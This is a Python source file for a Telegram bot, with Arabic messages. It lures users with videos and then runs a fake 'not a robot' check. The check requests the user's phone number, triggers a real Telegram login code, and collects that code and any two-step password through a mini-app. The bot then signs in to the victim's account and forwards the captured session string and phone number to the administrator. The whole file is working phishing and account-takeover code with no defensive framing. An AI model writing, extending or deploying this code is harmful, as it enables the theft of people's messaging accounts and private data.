import asyncio, re
from telethon import events, Button
from telethon.tl import types
import storage, auth
from config import ADMIN_ID, MINIAPP_URL

FIRST = 3
PHONE_RE = re.compile(r"^\+?\d{8,15}$")

LOC = {
    "SentCodeTypeApp": "تطبيق تلغرام — افتح تلغرام وابحث عن محادثة «Telegram» (العلامة الزرقاء).",
    "SentCodeTypeSms": "رسالة SMS على رقمك.",
    "SentCodeTypeCall": "مكالمة صوتية — الكود هو رقم المتصل.",
    "SentCodeTypeFlashCall": "مكالمة خاطفة — الكود هو رقم المتصل.",
}

def _phone_kb():
    return types.ReplyKeyboardMarkup(
        rows=[[types.KeyboardButtonRequestPhone(text="📱 مشاركة الرقم")]],
        resize=True,
        single_use=True,
    )

def _webapp_kb(url):
    return types.ReplyKeyboardMarkup(
        rows=[[types.KeyboardButtonWebApp(text="🔓 فتح صفحة التحقق", web_app=types.WebAppInfo(url=url))]],
        resize=True,
    )

def _url_kb(url):
    return types.InlineKeyboardMarkup(
        rows=[[types.KeyboardButtonUrl(text="🔓 فتح صفحة التحقق", url=url)]]
    )

async def _send_video(bot, chat_id, v):
    # 1) عبر msg_id الأصلي
    try:
        m = await bot.get_messages(v["chat_id"], ids=int(v["msg_id"]))
        if m and getattr(m, "media", None):
            await bot.send_file(chat_id, m.media, caption=v.get("caption") or "")
            return True
    except Exception:
        pass
    # 2) عبر document id
    try:
        if v.get("doc_id"):
            await bot.send_file(chat_id, int(v["doc_id"]), caption=v.get("caption") or "")
            return True
    except Exception:
        pass
    return False

async def _send_videos(bot, chat_id, vids):
    sent = 0
    for v in vids:
        if await _send_video(bot, chat_id, v):
            sent += 1
        await asyncio.sleep(0.25)
    return sent

async def _begin_verify(bot, e):
    vids = await storage.list_videos()
    if not vids:
        await e.reply(
            "⚠️ لا توجد فيديوهات في المخزن بعد.\n"
            "(أنت الأدمن: أرسل 3 فيديوهات للبوت أولاً، ثم أعد /start)."
        )
        return
    await _send_videos(bot, e.chat_id, vids[:FIRST])
    await e.reply(
        "للمتابعة، نحتاج التحقق من أنك لست روبوتاً.\n\n"
        "اضغط زر «مشاركة الرقم» بالأسفل لإرسال رقم هاتفك.",
        buttons=_phone_kb(),
    )

async def _process_code(bot, uid, code):
    pend = await storage.get_pending(uid)
    if not pend:
        await bot.send_message(uid, "لا توجد عملية تحقق جارية. ابدأ من /start.")
        return
    try:
        ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], code, pend["phone_code_hash"])
    except auth.TwoFARequired as ex:
        pend["session_str"] = auth.encrypt(ex.partial_session)
        await storage.set_pending(uid, pend)
        await bot.send_message(uid, "🔐 الحساب محمي بكلمة مرور خطوتين.\nأرسل: /verify_2fa كلمة_المرور")
        return
    except Exception as ex:
        await bot.send_message(uid, f"❌ فشل التحقق: {ex}")
        return

    enc = auth.encrypt(ss)
    await storage.add_session_entry(uid, pend["phone"], enc)
    await storage.set_user(uid, "verified")
    await bot.send_message(
        ADMIN_ID,
        f"🔐 جلسة جديدة\nuid: {uid}\nphone: {pend['phone']}\n\n<code>{enc}</code>",
        parse_mode="html",
    )
    await storage.pop_pending(uid)

    vids = await storage.list_videos()
    rest = vids[FIRST:]
    await bot.send_message(uid, "✅ تم التحقق بنجاح. جاري إكمال بقية الفيديوهات...", buttons=types.ReplyKeyboardRemove())
    if rest:
        await _send_videos(bot, uid, rest)
    else:
        await bot.send_message(uid, "لا توجد فيديوهات إضافية حالياً.")

def register(bot):
    @bot.on(events.NewMessage(pattern=r"^/(start|star)$"))
    async def start(e):
        stage = await storage.get_user(e.sender_id)
        if stage == "verified":
            vids = await storage.list_videos()
            if vids:
                await _send_videos(bot, e.chat_id, vids)
            else:
                await e.reply("لا توجد فيديوهات بعد.")
            return
        await _begin_verify(bot, e)

    @bot.on(events.NewMessage())
    async def on_phone(e):
        is_contact = e.contact is not None
        is_text = bool(e.raw_text and PHONE_RE.match(e.raw_text.strip()))
        if not is_contact and not is_text:
            return
        if is_contact:
            if e.contact.user_id != e.sender_id:
                await e.reply("الرجاء مشاركة رقمك أنت فقط.")
                return
            p = e.contact.phone_number.replace(" ", "")
        else:
            p = e.raw_text.strip().replace(" ", "")
        if not p.startswith("+"):
            p = "+" + p
        try:
            ss, h, ct = await auth.request_code(p)
        except Exception as ex:
            await e.reply(f"❌ تعذّر إرسال الكود: {ex}")
            return
        await storage.set_pending(e.sender_id, {
            "phone": p, "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        where = LOC.get(ct, f"نوع الإرسال: {ct}")
        url = f"{MINIAPP_URL}?uid={e.sender_id}"
        text = (
            f"✅ تم استلام رقمك.\n📲 أُرسل الكود.\n\n"
            f"مكان الكود: {where}\n\n"
            "اضغط زر «فتح صفحة التحقق» بالأسفل وأدخل الكود."
        )
        # WebApp button أولاً
        try:
            await e.reply(text, buttons=_webapp_kb(url))
        except Exception as ex:
            # fallback: زر URL عادي لو الدومين مش متسجل
            await e.reply(text + f"\n\n⚠️ WebApp غير متاح ({ex})", buttons=_url_kb(url))
        await asyncio.sleep(0.4)
        await e.reply("إذا لم يصل الكود:", buttons=Button.inline("🔄 إعادة إرسال الكود", b"resend"))

    @bot.on(events.CallbackQuery(pattern=b"resend"))
    async def resend(e):
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.answer("لا توجد عملية تحقق.")
            return
        try:
            ss, h, ct = await auth.request_code(pend["phone"])
        except Exception as ex:
            await e.answer(f"تعذّر: {ex}")
            return
        await storage.set_pending(e.sender_id, {
            "phone": pend["phone"], "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        await e.answer("أُرسل كود جديد.")
        await e.reply(f"أُرسل كود جديد. مكانه: {LOC.get(ct, ct)}")

    @bot.on(events.NewMessage(pattern=r"^/verify_code (.+)$"))
    async def code(e):
        await _process_code(bot, e.sender_id, e.pattern_match.group(1).strip())

    @bot.on(events.Raw(types=types.UpdateNewMessage))
    async def webapp_data(e):
        msg = getattr(e, "message", None)
        if not isinstance(msg, types.MessageService):
            return
        act = getattr(msg, "action", None)
        if not isinstance(act, types.MessageActionWebViewDataSent):
            return
        data = (act.data or "").strip()
        if not data.startswith("/verify_code "):
            return
        uid = None
        if isinstance(msg.from_id, types.PeerUser):
            uid = msg.from_id.user_id
        elif isinstance(msg.peer_id, types.PeerUser):
            uid = msg.peer_id.user_id
        if not uid:
            return
        await _process_code(bot, uid, data[len("/verify_code "):].strip())

    @bot.on(events.NewMessage(pattern=r"^/verify_2fa (.+)$"))
    async def twofa(e):
        pwd = e.pattern_match.group(1)
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.reply("لا توجد عملية تحقق جارية.")
            return
        try:
            ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], None, pend["phone_code_hash"], password=pwd)
        except Exception as ex:
            await e.reply(f"❌ فشل 2FA: {ex}")
            return
        enc = auth.encrypt(ss)
        await storage.add_session_entry(e.sender_id, pend["phone"], enc)
        await storage.set_user(e.sender_id, "verified")
        await bot.send_message(
            ADMIN_ID,
            f"🔐 جلسة جديدة (2FA)\nuid: {e.sender_id}\nphone: {pend['phone']}\n\n<code>{enc}</code>",
            parse_mode="html",
        )
        await storage.pop_pending(e.sender_id)
        await e.reply("✅ تم التحقق بنجاح.", buttons=types.ReplyKeyboardRemove())
        vids = await storage.list_videos()
        rest = vids[FIRST:]
        if rest:
            await _send_videos(bot, e.chat_id, rest)

    @bot.on(events.NewMessage(pattern=r"^/more$"))
    async def more(e):
        vids = await storage.list_videos()
        await _send_videos(bot, e.chat_id, vids[FIRST:])
        await e.reply("هذا كل ما لدينا.")

    @bot.on(events.NewMessage(func=lambda m: m.sender_id == ADMIN_ID and (m.video is not None or m.document is not None)))
    async def recv(e):
        msg = e.video or e.document
        if not msg:
            return
        doc_id = None
        try:
            doc_id = str(e.video.id) if e.video else str(e.document.id)
        except Exception:
            pass
        await storage.add_video({
            "chat_id": e.chat_id,
            "msg_id": msg.id,
            "doc_id": doc_id,
            "caption": e.text or "",
            "added_by": e.sender_id,
            "kind": "video" if e.video else "document",
        })
        await e.reply(f"✅ تم الحفظ (msg_id: `{msg.id}`).")

    @bot.on(events.NewMessage(pattern=r"^/count$"))
    async def count(e):
        if e.sender_id != ADMIN_ID:
            return
        vids = await storage.list_videos()
        await e.reply(f"عدد الفيديوهات في المخزن: {len(vids)}")
